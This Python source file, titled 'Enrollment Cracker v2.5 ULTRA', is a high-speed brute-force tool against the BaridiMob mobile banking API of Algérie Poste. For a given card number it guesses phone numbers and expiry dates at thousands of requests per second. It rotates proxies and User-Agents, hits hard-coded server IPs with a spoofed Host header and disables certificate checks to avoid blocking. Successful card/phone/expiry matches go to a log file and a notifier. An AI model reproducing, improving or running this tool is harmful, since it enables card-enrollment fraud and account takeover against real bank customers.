# enrollment_cracker/attacker_v25.py
"""
Enrollment Cracker v2.5 ULTRA - HTTP/2 High-Performance Edition
Target: 5000+ req/s with httpx and HTTP/2 multiplexing

Key Improvements:
- HTTP/2 multiplexing (multiple requests per connection)
- Connection pool: 10,000 (up from 2,000)
- Timeout: 2s (down from 5s)
- Keep-alive: 5,000 connections
- Batch request support
"""

import asyncio
import httpx
import time
import json
import os
import ssl
from typing import Optional, Dict, Any
from collections import defaultdict

from config import (
    MOBILE_API_URL, MOBILE_HEADERS, MOBILE_API_USER_AGENTS,
    CONCURRENCY, TIMEOUT, TARGET_IP
)
from generator import PayloadGenerator, ProgressTracker
from utils import C, format_phone, generate_mb_model
from logger import log_error
from notifier import notify_hit


# SSL Context (disable verification for speed)
SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE


def log_hit(phone, card, expiry, response):
    """Log successful hit to file."""
    try:
        os.makedirs("logs", exist_ok=True)
        with open("logs/successful_enrollments.txt", "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | {phone} | {card} | {expiry}\n")
    except Exception:
        pass


class UltraSessionPool:
    """
    Ultra-fast session pool using httpx with HTTP/2.
    
    Features:
    - HTTP/2 multiplexing (6-10 requests per connection)
    - 10,000 max connections
    - 5,000 keep-alive connections
    - 2s timeout (aggressive)
    """
    
    def __init__(self, pool_size=100, direct_mode=True, proxy_manager=None):
        self.pool_size = pool_size
        self.direct_mode = direct_mode
        self.proxy_manager = proxy_manager
        self._queue = asyncio.Queue(maxsize=pool_size * 2)
        self._stop = asyncio.Event()
        self._refill_task = None
        self.stats = {'created': 0, 'failed': 0}
        
        # HTTP/2 Limits (ULTRA MODE)
        self.limits = httpx.Limits(
            max_connections=10000,        # 5x increase
            max_keepalive_connections=5000,  # Keep-alive pool
            keepalive_expiry=30.0
        )
        
        # Timeout (BALANCED FOR INITIAL CONNECTION)
        self.timeout = httpx.Timeout(
            5.0,           # Default timeout
            connect=10.0,  # Specific connect timeout
            read=5.0,
            write=5.0,
            pool=5.0
        )
        
    async def _init_one(self, client: httpx.AsyncClient = None):
        """Initialize one session via GET request."""
        try:
            # Use random User-Agent
            import random
            headers = MOBILE_HEADERS.copy()
            headers['User-Agent'] = random.choice(MOBILE_API_USER_AGENTS)
            
            # Proxy logic
            proxy_url = None
            if not self.direct_mode and self.proxy_manager:
                proxy = await self.proxy_manager.get_proxy()
                if not proxy:
                    return False
                proxy_url = proxy.url

            # Force Direct IP if direct_mode is enabled
            url = MOBILE_API_URL
            if self.direct_mode:
                # Rotate between multiple known IPs for baridimob
                target_ips = ["105.101.218.156", "105.101.218.157", "105.101.218.158", "80.249.65.98"]
                import random
                target_ip = random.choice(target_ips)
                url = url.replace("baridimob.poste.dz", target_ip)
                headers['Host'] = "baridimob.poste.dz"
            
            # Create temporary client for proxy if needed
            fetcher = client
            local_fetcher = False
            if proxy_url:
                fetcher = httpx.AsyncClient(
                    proxy=proxy_url,
                    headers=headers,
                    timeout=self.timeout,
                    verify=False,
                    http2=False # Use HTTP/1.1 for initial proxy fetch for stability
                )
                local_fetcher = True
            
            try:
                # GET request to initialize session
                resp = await fetcher.get(
                    url,
                    headers=headers if not proxy_url else None, # headers already in fetcher
                    timeout=self.timeout
                )
                
                if resp.status_code == 200:
                    body = resp.text
                    mb_val = generate_mb_model(body)
                    if mb_val:
                        cookies = dict(resp.cookies)
                        await self._queue.put((cookies, mb_val, headers['User-Agent'], time.time(), proxy_url))
                        self.stats['created'] += 1
                        if self.proxy_manager and proxy_url:
                            self.proxy_manager.report_success(proxy_url)
                        return True
                    else:
                        pass # Silently fail for cleaning
                elif resp.status_code == 403:
                    if self.proxy_manager and proxy_url:
                        self.proxy_manager.report_failure(proxy_url, immediate=True) # Banned proxy
                else:
                    if self.proxy_manager and proxy_url:
                        self.proxy_manager.report_failure(proxy_url)
                        
            finally:
                if local_fetcher and fetcher:
                    await fetcher.aclose()
                    
        except Exception as e:
            self.stats['failed'] += 1
            print(f"  {C.RED}[INIT ERROR] {type(e).__name__}: {str(e)}{C.RESET}")
    
    async def _refill_loop(self, client: httpx.AsyncClient):
        """Continuous refill loop."""
        sem = asyncio.Semaphore(20)  # 20 concurrent init workers
        
        async def worker():
            while not self._stop.is_set():
                try:
                    if self._queue.qsize() < self.pool_size:
                        async with sem:
                            await self._init_one(client)
                    else:
                        await asyncio.sleep(0.5)
                except asyncio.CancelledError:
                    break
                except Exception:
                    pass
        
        # Start 20 workers
        workers = [asyncio.create_task(worker()) for _ in range(20)]
        await asyncio.gather(*workers, return_exceptions=True)
    
    async def start(self, client: httpx.AsyncClient):
        """Start the session pool."""
        if not self._refill_task or self._refill_task.done():
            self._refill_task = asyncio.create_task(self._refill_loop(client))
            print(f"  {C.CYAN}⚡ Ultra Session Pool started (HTTP/2 enabled){C.RESET}")
    
    async def get(self):
        """Get one session from pool."""
        try:
            return await asyncio.wait_for(self._queue.get(), timeout=10.0)
        except asyncio.TimeoutError:
            return None
    
    def pool_size_current(self):
        return self._queue.qsize()
    
    async def stop(self):
        """Stop the pool."""
        self._stop.set()
        if self._refill_task:
            self._refill_task.cancel()


class UltraAttacker:
    """
    Ultra-high-performance attacker using httpx + HTTP/2.
    
    Target: 500-1000 req/s per process
    With 8 processes: 4000-8000 req/s total
    """
    
    def __init__(self, direct_mode=True, audit_mode=False, proxy_manager=None):
        self.direct_mode = direct_mode
        self.audit_mode = audit_mode
        self.proxy_manager = proxy_manager
        self.concurrency = CONCURRENCY
        
        # Stats
        self.stats = defaultdict(int)
        self.stats['start_time'] = time.time()
        
        # State
        self.stop_event = asyncio.Event()
        self.found_valid_data = False
        self.found_expiry = None
        self.current_card_total = 0
        
        # Session pool
        self.session_pool = UltraSessionPool(
            pool_size=100, 
            direct_mode=direct_mode,
            proxy_manager=proxy_manager
        )
        
        # HTTP/2 Client (shared across all requests)
        self.client = None
    
    def reset_stats(self):
        """Reset attack statistics."""
        self.stats = defaultdict(int)
        self.stats['start_time'] = time.time()
        self.stop_event.clear()
        self.found_valid_data = False
        self.found_expiry = None
    
    async def _create_client(self, proxy=None):
        """Create httpx client with HTTP/2."""
        if proxy:
            # Create client per proxy for isolated connection pooling or use mounts?
            return httpx.AsyncClient(
                proxy=proxy,
                limits=self.session_pool.limits,
                timeout=self.session_pool.timeout,
                http2=True,
                verify=False
            )
            
        if not self.client:
            self.client = httpx.AsyncClient(
                limits=self.session_pool.limits,
                timeout=self.session_pool.timeout,
                http2=True,  # Enable HTTP/2!
                verify=False  # Disable SSL verification for speed
            )
        return self.client
    
    def _handle_response(self, text, status, phone, card, expiry):
        """Handle API response."""
        if status == 200:
            try:
                data = json.loads(text)
                result = data.get('result', -1)
                
                if result == 0:
                    # SUCCESS!
                    self.stats['hits'] += 1
                    self.found_valid_data = True
                    self.found_expiry = expiry
                    
                    log_hit(phone, card, expiry, text)
                    notify_hit(phone, card, expiry, self.stats['requests'], time.time() - self.stats['start_time'])
                    
                    print(f"\n  {C.BG_GREEN}{C.WHITE}{C.BOLD}  ✓ HIT: {expiry}  {C.RESET}")
                    print(f"  {C.GREEN}Card: {card}{C.RESET}")
                    print(f"  {C.GREEN}Phone: {phone}{C.RESET}")
                    
                elif result == 1:
                    # Invalid data
                    self.stats['invalid'] += 1
                    
            except json.JSONDecodeError:
                pass
    
    async def _check_enrollment(self, phone: str, card: str, expiry: str):
        """Check one enrollment combination."""
        # Get session from pool
        cached = await self.session_pool.get()
        if not cached:
            self.stats['failures'] += 1
            return
        
        cookies, mb_val, user_agent, _, proxy_url = cached
        
        # Prepare request
        phone_fmt = f"{phone[:4]} {phone[4:]}"
        
        payload = {
            'int_cardNumber': card,
            'int_expiryDate': expiry,
            'int_phoneNumber': phone_fmt,
            'mb_model': mb_val
        }
        
        headers = MOBILE_HEADERS.copy()
        headers['User-Agent'] = user_agent
        
        # Force Direct IP if direct_mode is enabled
        url = MOBILE_API_URL
        if self.direct_mode and TARGET_IP:
            url = url.replace("baridimob.poste.dz", TARGET_IP)
            headers['Host'] = "baridimob.poste.dz"
        
        local_client = None
        try:
            if proxy_url:
                local_client = await self._create_client(proxy=proxy_url)
                client = local_client
            else:
                client = await self._create_client()
            
            resp = await client.post(
                url,
                data=payload,
                headers=headers,
                cookies=cookies,
                timeout=self.session_pool.timeout
            )
            
            self.stats['requests'] += 1
            
            if resp.status_code == 200:
                self._handle_response(resp.text, resp.status_code, phone, card, expiry)
                if self.proxy_manager and proxy_url:
                    self.proxy_manager.report_success(proxy_url)
                # Put session back
                await self.session_pool._queue.put(cached)
            elif resp.status_code in (403, 429, 503):
                self.stats['failures'] += 1
                if self.proxy_manager and proxy_url:
                    self.proxy_manager.report_failure(proxy_url)
            else:
                self.stats['failures'] += 1
                
        except Exception as e:
            self.stats['failures'] += 1
            if self.proxy_manager and proxy_url:
                self.proxy_manager.report_failure(proxy_url)
            # log_error("API_Request", "NetworkError", f"{type(e).__name__}: {str(e)}")
        finally:
            if local_client:
                await local_client.aclose()
    
    def _print_stats(self):
        """Print attack statistics."""
        elapsed = time.time() - self.stats['start_time']
        rps = self.stats['requests'] / elapsed if elapsed > 0 else 0
        
        eta = "N/A"
        if rps > 0 and self.current_card_total > 0:
            remaining = self.current_card_total - self.stats['requests']
            eta_sec = remaining / rps
            eta = f"{eta_sec/60:.1f}m" if eta_sec > 60 else f"{eta_sec:.0f}s"
        
        pool_size = self.session_pool.pool_size_current()
        
        print(f"\rSPEED: {rps:.1f} req/s | REQ: {self.stats['requests']} | "
              f"HIT: {C.GREEN}{self.stats['hits']}{C.RESET} | "
              f"FAIL: {C.RED}{self.stats['failures']}{C.RESET} | "
              f"Pool: {pool_size} | ETA: {eta}", end='', flush=True)
    
    async def start_discovery(self, phone_mask: str, card: str, expiry_mask: str, start_index: int = 0):
        """Start the discovery attack."""
        card_prefix = card[:8]
        self.current_card_total = PayloadGenerator.count_combinations(
            phone_mask, expiry_mask, card_prefix=card_prefix
        )
        
        # Start session pool
        client = await self._create_client()
        await self.session_pool.start(client)
        
        # Load progress
        progress_file = f"logs/progress_{card}.json"
        if start_index == 0 and os.path.exists(progress_file):
            try:
                with open(progress_file, "r") as f:
                    data = json.load(f)
                    start_index = data.get("index", 0)
                    if start_index < self.current_card_total:
                        print(f"  {C.YELLOW}♻️ Resuming from index {start_index:,}...{C.RESET}")
            except:
                pass
        
        self.reset_stats()
        
        # Stats printer
        async def stats_printer():
            while not self.stop_event.is_set():
                await asyncio.sleep(1)
                self._print_stats()
        
        stats_task = asyncio.create_task(stats_printer())
        
        # Worker pool
        queue = asyncio.Queue(maxsize=self.concurrency * 2)
        
        async def worker():
            while not self.stop_event.is_set():
                try:
                    item = await asyncio.wait_for(queue.get(), timeout=1.0)
                    p, c, e = item
                    await self._check_enrollment(p, c, e)
                    queue.task_done()
                except asyncio.TimeoutError:
                    continue
                except Exception:
                    pass
        
        # Start workers
        workers = [asyncio.create_task(worker()) for _ in range(self.concurrency)]
        print(f"  🚀 Ultra Attack started! ({self.concurrency} workers, HTTP/2 enabled)")
        
        # Feed combinations
        for idx, phone, expiry in PayloadGenerator.generate_all_combinations(
            phone_mask, expiry_mask, card_prefix=card_prefix
        ):
            if idx < start_index:
                continue
            
            if self.stop_event.is_set() or self.found_valid_data:
                break
            
            await queue.put((phone, card, expiry))
            
            # Save progress every 200 requests
            if idx % 200 == 0:
                with open(progress_file, "w") as f:
                    json.dump({"index": idx, "time": time.time(), "phone": phone, "expiry": expiry}, f)
        
        # Wait for completion
        await queue.join()
        
        # Cleanup
        self.stop_event.set()
        stats_task.cancel()
        for w in workers:
            w.cancel()
        
        print(f"\n  {C.CYAN}Attack completed!{C.RESET}")
    
    async def cleanup(self):
        """Cleanup resources."""
        await self.session_pool.stop()
        if self.client:
            await self.client.aclose()
